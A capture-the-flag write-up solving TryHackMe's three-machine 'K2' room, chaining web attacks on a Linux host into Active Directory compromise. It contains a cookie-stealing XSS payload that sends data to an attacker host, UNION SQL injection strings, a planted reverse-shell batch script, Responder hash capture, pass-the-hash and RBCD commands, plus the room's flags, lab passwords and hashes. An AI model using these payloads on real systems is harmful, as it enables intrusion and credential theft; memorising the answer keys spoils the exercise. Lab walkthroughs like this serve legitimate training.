---
tags:
  - CTF
  - TryHackMe
  - writeup
  - adcs
  - backup-operators
  - bloodhound
  - linux
  - log-analysis
  - multi-machine
  - rbcd
  - registry-dump
  - responder
  - secretsdump
  - sqli
  - ssh
  - vhost
  - windows
  - xss
  - linux-+-active-directory
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{9e04a7419a2b7a86163496271a8a95dd}
  user: THM{400002b4b9fa7decb59019364388b8a3}
  root: THM{2000099729df1a4ec18bc0346d36b5ba}
---

# K2 — TryHackMe

## Summary
Three sequential machines. Findings from each machine unlock the next. Linux webserver → Windows Domain Controller (K2Server) → Windows Root Domain Controller (K2RootDC). Must do thorough post-exploitation at each stage or the next machine stalls.

---

## Flags and Answers

### Base Camp (Linux)
| Question | Answer |
|---|---|
| User flag | `THM{9e04a7419a2b7a86163496271a8a95dd}` |
| Credentials with server access (alphabetical) | `james:Pwd@9tLNrC3!,root:RdzQ7MSKt)fNaz3!,rose:vRMkaVgdfxhW!8` |
| Full names on display (alphabetical) | `James Bold, Rose Bud` |

### Middle Camp (Windows DC — K2Server.k2.thm)
| Question | Answer |
|---|---|
| User flag | `THM{3e5a19a9ba91881f4d7852d92126a97f}` |
| Usernames found (alphabetical, excl. Administrator) | `j.bold,j.smith,r.bud` |
| Root flag | `THM{a7e9c8149fec53865eff983143b1f5ba}` |
| Administrator NTLM hash | `9545b61858c043477c350ae86c37b32f` |

### The Summit (Windows Root DC — K2RootDC.k2.thm)
| Question | Answer |
|---|---|
| User flag | `THM{400002b4b9fa7decb59019364388b8a3}` |
| Root flag | `THM{2000099729df1a4ec18bc0346d36b5ba}` |

---

## Base Camp

### Recon

```bash
echo "<IP> k2.thm" >> /etc/hosts

nmap -T4 -n -sC -sV -Pn -p- k2.thm
# 22/SSH, 80/HTTP (nginx) — static site at k2.thm/

# Vhost fuzzing
ffuf -u 'http://k2.thm/' \
  -H "Host: FUZZ.k2.thm" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -mc all -fs 13229
# Finds: admin.k2.thm, it.k2.thm

echo "<IP> admin.k2.thm it.k2.thm" >> /etc/hosts
```

- `http://it.k2.thm/` — IT ticket system with registration
- `http://admin.k2.thm/` — Admin IT Ticket View (login required)

### XSS → Cookie Theft → Admin Access

The ticket `description` field on `it.k2.thm` is vulnerable to stored XSS. An admin reviews tickets on `admin.k2.thm`.

```javascript
// xss.js hosted on attacker HTTP server
fetch("http://<YOUR_IP>/?c=" + btoa(document.cookie));
```

```html
<!-- Ticket description payload -->
<script src="http://<YOUR_IP>/xss.js"></script>
```

```bash
python3 -m http.server 80
# Wait for admin to view ticket → receive base64-encoded cookie
echo "<b64_value>" | base64 -d
# session=eyJ...
```

Set the stolen cookie in browser → access `http://admin.k2.thm/dashboard`.

### SQL Injection → Credential Dump

The admin dashboard has a ticket search form vulnerable to UNION-based SQLi.

```
# Column count discovery
title=a' UNION SELECT 1,2,3;#

# Enumerate databases
title=a' UNION SELECT 1,group_concat(schema_name),3 from information_schema.schemata;#
# → information_schema, performance_schema, ticketsite

# Dump credentials
title=a' UNION SELECT 1,group_concat(admin_username,':',admin_password SEPARATOR '\n'),3 from ticketsite.admin_auth;#
```

Recovered credentials (DB dump): `james`, `rose`, `bob`, `steve`, `cait`, `xu`, `ash` with passwords.

### SSH as james → User Flag

```bash
# Build combo list from DB dump, spray SSH
hydra -C combolist.txt ssh://k2.thm
# james:Pwd@9tLNrC3! → SSH works

ssh james@k2.thm
cat ~/user.txt
# THM{9e04a7419a2b7a86163496271a8a95dd}
```

### Escalate to root via nginx log

```bash
id
# uid=1002(james) gid=1002(james) groups=1002(james),4(adm)
# adm group = read most system logs

grep -Ri 'pass' /var/log/nginx/
# access.log.1: GET /login?username=rose&password=RdzQ7MSKt)fNaz3!
# Note: this password works for ROOT not rose
```

> [!warning] Credential Mismatch in Logs
> The nginx log shows rose's username but the password actually works for root, not rose. Don't assume the username in a log entry matches the account the password belongs to -- always test against multiple accounts.

```bash
su - root
# Password: RdzQ7MSKt)fNaz3!
cat /root/root.txt
```

### Post-exploitation (critical for Middle Camp)

```bash
# Full names in /etc/passwd
cat /etc/passwd | grep sh$
# rose:x:1001:1001:Rose Bud:/home/rose:/bin/bash
# james:x:1002:1002:James Bold:/home/james:/bin/bash

# Rose's actual password in bash history
cat /home/rose/.bash_history
# sudo su
# vRMkaVgdfxhW!8  ← rose's password
```

Carry forward: `james:Pwd@9tLNrC3!`, `rose:vRMkaVgdfxhW!8`, full names `Rose Bud`, `James Bold`.

> [!important] Post-Exploitation Before Moving On
> Every credential, full name, and password from Base Camp is required for Middle Camp. Skipping thorough post-exploitation here (bash_history, /etc/passwd, log files) will stall progress on the next machine.

---

## Middle Camp

### Recon

```bash
echo "<IP2> K2SERVER k2.thm k2server.k2.thm" >> /etc/hosts
nmap -T4 -n -sC -sV -Pn -p- K2SERVER
# DC: 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985
```

### Username Generation → Kerbrute Validation

```bash
# Generate AD-style usernames from full names
cat fullnames.txt
# Rose Bud
# James Bold

username-anarchy -i fullnames.txt > possible_usernames.txt

kerbrute userenum --dc K2SERVER -d k2.thm possible_usernames.txt
# r.bud@k2.thm ✓
# j.bold@k2.thm ✓
```

### WinRM as r.bud

```bash
# Rose's password from Base Camp bash history
nxc winrm k2server.k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8'
# (Pwn3d!)

evil-winrm -i k2server.k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8'
type C:\Users\r.bud\Desktop\user.txt
# THM{3e5a19a9ba91881f4d7852d92126a97f}
```

### Password Policy Hint → Brute-force j.bold

```
C:\Users\r.bud\Documents\notes.txt — James kept base password "rockyou", added 2 chars (1 special, 1 digit 0-9)
C:\Users\r.bud\Documents\note_to_james.txt — confirms old password was "rockyou"
```

```python
# Generate password mutations
import string
base_pass = "rockyou"
for i in range(0, 10):
    for sc in string.punctuation:
        print(f"{base_pass}{sc}{i}")
        print(f"{base_pass}{i}{sc}")
        print(f"{sc}{i}{base_pass}")
        # ... all permutations
```

```bash
kerbrute bruteuser --dc K2SERVER -d k2.thm james_possible_passwords.txt j.bold
# j.bold:<cracked_password>
```

### BloodHound → GenericAll on j.smith

```bash
bloodhound-python -ns <IP2> --dns-tcp \
  -u 'j.bold' -p '<password>' \
  --zip -c All -d k2.thm
# j.bold → IT STAFF 1 group → GenericAll on j.smith
```

```bash
# Reset j.smith's password
net rpc password 'j.smith' 'NewPassword123@' \
  -U 'K2.THM'/'j.bold'%'<password>' \
  -S 'k2server.k2.thm'

evil-winrm -i k2server.k2.thm -u 'j.smith' -p 'NewPassword123@'
```

> [!tip] GenericAll = Password Reset
> When BloodHound shows GenericAll on a user, the simplest abuse is `net rpc password` to reset their password. No need for complex delegation attacks on user objects.

### Backup Operators → Registry Dump → Hashes

```bash
# j.smith is member of Backup Operators group
# Backup Operators can read/backup any file including registry hives

# Save registry hives (requires Backup Operators privilege)
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive

# Download to Kali
download C:\Temp\sam.hive
download C:\Temp\system.hive
download C:\Temp\security.hive

# Extract hashes
secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL
# Administrator NTLM: 9545b61858c043477c350ae86c37b32f
```

```bash
# PTH as Administrator → root flag
evil-winrm -i k2server.k2.thm -u Administrator \
  -H '9545b61858c043477c350ae86c37b32f'
type C:\Users\Administrator\Desktop\root.txt
# THM{a7e9c8149fec53865eff983143b1f5ba}
```

Carry forward: Administrator NTLM `9545b61858c043477c350ae86c37b32f`, usernames `j.smith`, `r.bud`, `j.bold`.

---

## The Summit

### Recon

```bash
echo "<IP3> K2ROOTDC k2.thm K2RootDC.k2.thm" >> /etc/hosts
nmap -T4 -n -sC -sV -Pn -p- K2ROOTDC
# DC ports + 5985 WinRM

# Test Middle Camp Administrator hash against j.smith
nxc winrm K2RootDC.k2.thm \
  -u 'j.smith' \
  -H '9545b61858c043477c350ae86c37b32f'
# (Pwn3d!) — hash reuse across DCs

evil-winrm -i K2RootDC.k2.thm -u j.smith \
  -H '9545b61858c043477c350ae86c37b32f'
type C:\Users\j.smith\Desktop\user.txt
# THM{400002b4b9fa7decb59019364388b8a3}
```

### Script Hijack → Shell as o.armstrong

```bash
# Interesting directory at C:\
dir C:\
# C:\Scripts\

dir C:\Scripts\
# backup.bat — copies o.armstrong's notes.txt to Documents (runs as o.armstrong via scheduled task)

# Check permissions on the Scripts directory
icacls C:\Scripts
# j.smith has FullControl on the DIRECTORY (not the file)

# Delete existing script, plant reverse shell
del C:\Scripts\backup.bat

# Create new backup.bat with reverse shell payload
echo "C:\Windows\System32\cmd.exe /c powershell -e <b64_encoded_revshell>" > C:\Scripts\backup.bat

# Alternatively — plant UNC path reference to capture NTLMv2 hash via Responder
echo "@echo off" > C:\Scripts\backup.bat
echo "net use \\<YOUR_IP>\share" >> C:\Scripts\backup.bat

# On Kali
sudo responder -I tun0
# Wait for scheduled task to fire → captures o.armstrong NTLMv2 hash

hashcat -m 5600 o.armstrong.hash /usr/share/wordlists/rockyou.txt
# o.armstrong:<cracked_password>
```

### BloodHound → o.armstrong GenericWrite on DC

```bash
bloodhound-python -d k2.thm -c All \
  -u 'j.smith' --hashes 'aad3b435b51404eeaad3b435b51404ee:9545b61858c043477c350ae86c37b32f' \
  -dc K2RootDC.k2.thm -ns <IP3>

# o.armstrong → IT DIRECTOR group → GenericWrite on K2ROOTDC$ (computer object)
# GenericWrite on DC = RBCD path to domain compromise
```

> [!note] GenericWrite on DC Computer Object = RBCD
> GenericWrite on a computer object allows setting `msDS-AllowedToActOnBehalfOfOtherIdentity`, enabling Resource-Based Constrained Delegation. This is the standard escalation path when BloodHound shows GenericWrite on a DC.

### RBCD → Impersonate Administrator → Root

```bash
# Step 1: Add a machine account to the domain
addcomputer.py -method SAMR \
  -computer-name 'ATTACKERSYSTEM$' \
  -computer-pass 'Summer2018!' \
  -dc-host K2ROOTDC.K2.THM \
  -domain-netbios K2 \
  'K2.THM/o.armstrong:<password>'

# Step 2: Set RBCD — allow ATTACKERSYSTEM$ to delegate to K2ROOTDC$
rbcd.py \
  -delegate-from 'ATTACKERSYSTEM$' \
  -delegate-to 'K2ROOTDC$' \
  -action 'write' \
  'K2.THM/o.armstrong:<password>'

# Step 3: Request TGS impersonating Administrator
getST.py \
  -spn 'cifs/K2ROOTDC.K2.THM' \
  -impersonate 'Administrator' \
  'K2.THM/attackersystem$:Summer2018!'

export KRB5CCNAME=Administrator@cifs_K2ROOTDC.K2.THM@K2.THM.ccache

# Step 4: Dump all hashes
secretsdump.py -k -no-pass 'K2.THM/Administrator@K2ROOTDC.k2.thm'

# Step 5: Shell as Administrator
evil-winrm -i K2RootDC.k2.thm -u Administrator -H '<hash>'
type C:\Users\Administrator\Desktop\root.txt
# THM{2000099729df1a4ec18bc0346d36b5ba}
```

---

## Full Chain Summary

```
BASE CAMP (Linux):
  vhost fuzz → it.k2.thm + admin.k2.thm
  XSS stored → steal admin cookie → access admin.k2.thm
  UNION SQLi → dump credentials from ticketsite.admin_auth
  Hydra SSH spray → james shell
  adm group → nginx logs → root password (rose's cred reused)
  /etc/passwd → full names (Rose Bud, James Bold)
  .bash_history → rose's actual password

MIDDLE CAMP (Windows DC):
  username-anarchy → kerbrute → r.bud, j.bold
  r.bud WinRM (rose's password) → notes hint james password mutation
  Brute-force j.bold with rockyou+permutations
  BloodHound: j.bold GenericAll → j.smith → password reset
  j.smith: Backup Operators → reg save → secretsdump → Admin hash

THE SUMMIT (Root DC):
  j.smith + Middle Camp Admin hash → WinRM (reuse)
  C:\Scripts\backup.bat → scheduled task as o.armstrong
  Script hijack → Responder NTLM capture → crack o.armstrong
  BloodHound: o.armstrong GenericWrite on DC
  RBCD: addcomputer → rbcd.py → getST.py → secretsdump → Admin shell
```

---

## Key Concepts

**Post-exploitation chain dependency**
Each machine's enumeration unlocks the next. Full names from `/etc/passwd` feed `username-anarchy` on Middle Camp. The bash history password unlocks r.bud's WinRM. Admin hash from Middle Camp authenticates j.smith on The Summit. Skipping post-exploitation at any stage breaks the chain.

**Backup Operators → Registry Dump**
Backup Operators is a built-in Windows group that grants `SeBackupPrivilege` — the ability to read any file for backup purposes, bypassing DACL. This includes registry hives (SAM, SYSTEM, SECURITY), which contain local account NTLM hashes. No domain admin rights required — just membership in this frequently-overlooked group.

**Script hijack via directory permissions**
Write access to a directory containing a script run by a privileged account is functionally equivalent to write access to the script itself. Delete + recreate is the attack: the new file inherits your permissions but executes as the scheduled task user.

**Responder NTLM capture via UNC path in script**
A scheduled task script can be modified to include a `net use \\<attacker_IP>\share` reference. When it executes, Windows attempts NTLM authentication to the attacker's server. Responder captures the NTLMv2 hash, which is then cracked offline.

**Hash reuse across machines**
The Administrator hash from Middle Camp worked for the `j.smith` user on The Summit. Service accounts and domain accounts frequently reuse hashes/passwords across machines. Always test recovered hashes against all discovered usernames on the next target.

---

## Tools

| Tool | Purpose |
|---|---|
| `ffuf` | Virtual host discovery |
| `username-anarchy` | Generate AD username formats from full names |
| `kerbrute` | Kerberos username validation + brute-force |
| `bloodhound-python` | AD ACL collection |
| `net rpc password` | ForceChangePassword / GenericAll abuse |
| `secretsdump.py` | Extract hashes from registry hives or via Kerberos |
| `responder` | NTLMv2 hash capture from forced UNC auth |
| `addcomputer.py` | Create machine account in domain |
| `rbcd.py` | Set RBCD delegation attribute |
| `getST.py` | S4U2Proxy TGS for impersonation |
| `evil-winrm` | WinRM shell (PTH or cleartext) |

---

## Lessons Learned

1. **Post-exploitation is as important as initial access.** K2 is deliberately designed so that shallow post-exploitation on earlier machines blocks you on later ones. Always enumerate `/etc/passwd`, bash history, log files, and home directories before moving on.

2. **Backup Operators is a Tier 0 group in disguise.** It's not listed next to Domain Admins but it provides a direct path to every local hash on the machine. Treat it as a critical finding on any internal pentest.

3. **Directory write access = script code execution when a privileged task runs from that directory.** icacls on parent directories catches this. Don't just check file ACLs — check the containing folder.

4. **Responder + scheduled task = reliable NTLMv2 capture without user interaction.** If you can modify a script that runs automatically, a single UNC path reference is enough to capture a hash. No phishing, no waiting.

5. **GenericWrite on a computer object = domain compromise via RBCD.** The o.armstrong → IT DIRECTOR → GenericWrite on DC path is the same class of misconfiguration seen in Operation Endgame. Once you see GenericWrite on a computer in BloodHound, RBCD is always the move.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Directory / parameter fuzzing |
| `hydra` | Brute-force authentication |
| `hashcat` | Password hash cracking |
| `evil-winrm` | WinRM shell |
| `BloodHound` | Active Directory attack path mapping |
| `Impacket` | AD / SMB exploitation |
| `netcat` | Reverse shell listener / networking |
| `Responder` | LLMNR/NBT-NS poisoning |
| `ssh` | Remote shell access |

---

*TryHackMe — K2 | Pwned*
